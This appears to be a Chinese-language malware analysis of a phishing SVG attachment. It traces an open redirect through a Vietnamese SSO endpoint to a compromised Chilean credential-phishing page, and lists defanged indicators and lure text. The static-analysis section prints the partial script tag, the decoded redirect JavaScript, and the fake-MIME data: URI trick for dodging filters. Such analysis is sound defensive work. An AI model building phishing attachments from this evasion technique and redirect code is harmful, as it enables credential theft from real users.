# [sample] Web closure form.svg 伪随机 MIME 数据 URI 与越南 SSO 开放重定向钓鱼实样

* **攻击类型**：网页凭据钓鱼 · SVG 伪造 MIME `data:` URI 脚本走私与合法 SSO 开放重定向
* **活跃时间与地区**：2025-10-20 首次捕获（来源：MalwareBazaar） · 群发模板宏动态替换目标邮箱 · 单包实样大小 `1,071` 字节
* **涉事软件与样本**：
  * **恶意家族**：`SVG-FakeMIME-OpenRedirect-Phish`
  * **原始交付文件名**：`closure form.svg`
  * **滥用开放重定向跳板**：`hxxps://mobilead[.]vn/sso/s?url=...`（越南站点 SSO 接口）
  * **终局钓鱼域名**：`hxxps://cmdesmeralda[.]cl/wurycmz/1fchnwb/imn1uwl/l/l/#D`（智利被入侵域）
  * **模板宏槽位**：`##BASE64_MAIL3##`（由发信平台替换为 Base64 编码的受害者邮箱）
  * **样本 SHA-256**：`ce52c1135d67b4c0a27835f54bebd2aa5ac42b6b0dc18271bd61535c84a10ae5`
  * **本地样本总库路径**：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/SVG-FakeMIME-OpenRedirect-Phish_ce52c1135d67_ce52c1135d67b4c0a27835f54bebd2aa5ac42b6b0dc18271bd61535c84a10ae5.zip`；`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/SVG-FakeMIME-OpenRedirect-Phish_ce52c1135d67b4c0.svg`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：业务表单附件群发投递与全透明矢量伪装

* **行为序列与强迫交互**：
  1. 钓鱼群发平台在投递名为 `closure form.svg` 的业务表单附件时，将代码内预埋宏变量 `feather8479 = '##BASE64_MAIL3##'` 动态替换为目标收件人邮箱的 Base64 编码串。
  2. 为欺骗统计 SVG 图形节点数与可见元素的安全扫描器，文件内填充了透明 `<linearGradient>`、`<rect opacity="0"/>`、`<circle fill="transparent"/>` 与 `<polygon fill="rgba(0,0,0,0)"/>` 等全透明几何图形。
  3. 受害者收到业务邮件后双击附件，在默认浏览器中打开该空白画面 SVG。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段邮件正文具体话术；附件原始交付名称记录为 `closure form.svg`。

#### 阶段 2：伪随机 MIME `data:` 脚本执行与双层 Base64 解码外跳

* **行为序列与强迫交互**：
  1. 浏览器解析 `<script type="text/javascript" xlink:href="data:parasol9350/lawmaker5448;base64,...">` 标签时，忽略 `data:` URI 中虚构的随机 MIME 类型 `parasol9350/lawmaker5448`，仍依据 `type="text/javascript"` 执行 Base64 解码后的 JavaScript 代码。
  2. 外层脚本执行 `window.location.href = atob(...) + feather8479`，对内层 Base64 字符串二次解码后拼接受害者邮箱变量，驱动浏览器离开本地空白 SVG 页面。
  3. 首跳请求访问越南合法站点的单点登录接口 `hxxps://mobilead[.]vn/sso/s?url=...`，利用受信任站点的开放重定向漏洞规避域名黑名单拦截。

* **真实诱骗原话 / 界面文案**：同行为序列脱机跳板参照界面文案如下（说明：本样本实际呈现全透明空白画布并在后台静默跳转，以下为同类脱机 HTML/SVG 文档查看器跳板参照画面实景文字）：

> **【同行为序列参照界面 · 脱机文档查看器跳板卡片】**
> * `"Secure Document Viewer"`（安全文档查看器）
> * `"Click here to view document"`（点击此处查看文档）
> * `"(Mobile device detected)"`（检测到移动设备）
> * `"Protected content - Do not distribute"`（受保护内容 - 请勿分发）

![阶段 2 实景（同行为序列参照）：脱机 HTML/SVG 附件「Secure Document Viewer」前置点击跳板参照，画面显示虚线框卡片、蓝色 Click here to view document 按钮与 Protected content - Do not distribute 提示](../../assets/samples/web/a7184bef3952_offline_browser.png)

#### 阶段 3：SSO 重定向落地与预填邮箱口令框诱骗

* **行为序列与强迫交互**：
  1. `mobilead[.]vn` SSO 接口将请求重定向至 `url=` 参数指定的智利被入侵网站路径 `hxxps://cmdesmeralda[.]cl/wurycmz/1fchnwb/imn1uwl/l/l/#D`（附加 Base64 编码的目标邮箱）。
  2. 钓鱼落地页解码传入的邮箱参数并自动预填至仿冒企业登录框，诱导受害者输入密码查看业务表单文件。

* **真实诱骗原话 / 界面文案**：同行为序列企业文档口令验证参照界面文案如下（注：本样本 SVG 字节本身不含密码输入框，落地页源码未随单包归档，以下为同类预填邮箱文档密码验证页参照画面实景文字）：

> **【同行为序列参照界面 · 预填邮箱文档密码验证页】**
> * `"Enter password"`（输入密码）
> * `"This is a secured Document. Login to Access Document!"`（这是一个受保护文档。请登录以访问文档！）
> * `"Password"`（密码）
> * `"Scanned Document02901.pdf"`（扫描文档占位文件名）
> * `"Download"` / `"Terms of use"` / `"Privacy & cookies"`（下载 / 使用条款 / 隐私与 Cookie）

![阶段 3 实景（同行为序列参照）：解码渲染后的企业账号文档口令验证页参照，画面显示预填邮箱、Enter password 提示、Password 下划线输入框、Scanned Document02901.pdf 文件名与蓝色 Download 按钮，底部附带 Terms of use 与 Privacy & cookies 链接](../../assets/samples/web/8f04100e8545_offline_browser.png)

#### 阶段 4：凭据窃取与后续滥用

* **行为序列与强迫交互**：
  1. 受害者输入企业口令并点击提交后，凭据被发送至攻击者控制的后台收集接口。
  2. 攻击者利用窃取的企业凭据接管邮箱或进一步投递内部钓鱼邮件。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **全透明矢量噪声填充**：文件共 `1,071` 字节，通过多组不可见矢量元素伪装合法图形文档结构：
  * `<linearGradient id="g1">`（两个 `<stop>` 均设 `stop-color="transparent"`）
  * `<rect x="20" y="20" width="260" height="160" fill="none" opacity="0"/>`
  * `<circle cx="154" cy="120" r="52" fill="transparent"/>`
  * `<polygon points="50,50 210,50 120,150" fill="rgba(0,0,0,0)"/>`
  * `<g opacity="0"><ellipse cx="120" cy="101" rx="60" ry="30" fill="#fff"/></g>`
* **伪造随机 MIME 类型绕过静态正则**：外联脚本使用非标准随机串 `parasol9350/lawmaker5448` 逃避仅匹配 `data:text/javascript` 的过滤规则：
  ```xml
  <script type="text/javascript" xlink:href="data:parasol9350/lawmaker5448;base64,dHJ5IHsoYXN5bmMg..."></script>
  ```
* **双层 Base64 与发信宏拼接**：外层 Base64 解码为 `try {(async function() { window.location.href = atob("aHR0...") + feather8479; })() } catch (e) {}`，内层 `atob(...)` 解码直指 `https://mobilead.vn/sso/s?url=https%3A%2F%2Fcmdesmeralda%2Ecl%2Fwurycmz%2F1fchnwb%2Fimn1uwl%2Fl%2Fl%2F%23D`，并与 `<defs>` 内声明的 `var feather8479 = '##BASE64_MAIL3##';` 拼接实现单人定向预填。
* **静态边界说明**：本 SVG 样本仅负责脱机解码与两跳开放重定向，字节内不含 `<input type="password">` 或登录表单元素。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：无（本篇为本地归档单包实样静态逆向分析，关联背景见父级事件 `[事件] Greatness 面向M365的API代理与模糊文档诱饵AiTM钓鱼套件.md`）。
* **真实下载样本**：
  * MalwareBazaar 样本归档：[`ce52c1135d67b4c0a27835f54bebd2aa5ac42b6b0dc18271bd61535c84a10ae5`](https://bazaar.abuse.ch/sample/ce52c1135d67b4c0a27835f54bebd2aa5ac42b6b0dc18271bd61535c84a10ae5/)
  * 本地样本总库原始压缩包：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/SVG-FakeMIME-OpenRedirect-Phish_ce52c1135d67_ce52c1135d67b4c0a27835f54bebd2aa5ac42b6b0dc18271bd61535c84a10ae5.zip`
  * 本地样本总库解包文件：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/SVG-FakeMIME-OpenRedirect-Phish_ce52c1135d67b4c0.svg`
